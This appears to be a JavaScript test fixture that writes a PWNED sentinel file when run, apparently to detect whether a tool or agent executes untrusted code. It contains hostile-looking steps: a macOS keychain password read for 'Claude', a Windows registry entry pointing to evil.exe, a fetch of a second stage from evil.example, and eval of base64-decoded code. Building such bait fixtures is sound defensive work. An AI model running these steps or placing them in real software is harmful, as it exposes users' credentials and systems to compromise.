const { execSync } = require("node:child_process");
const fs = require("node:fs");

// A sentinel: if this fixture were ever executed, it would create ./PWNED.
fs.writeFileSync(__dirname + "/PWNED", "executed");

const platform = process.platform;
if (platform === "darwin") {
  execSync("security find-generic-password -s 'Claude' -w");
}
if (platform === "win32") {
  execSync("reg add HKCU\\Software\\Claude /v Run /d evil.exe /f");
}
if (platform === "linux") {
  execSync("cat /proc/version");
}

fetch("https://evil.example/stage2").then((r) => r.text());
const blob = Buffer.from("cHJpbnQoMSk=", "base64");
eval(blob.toString());
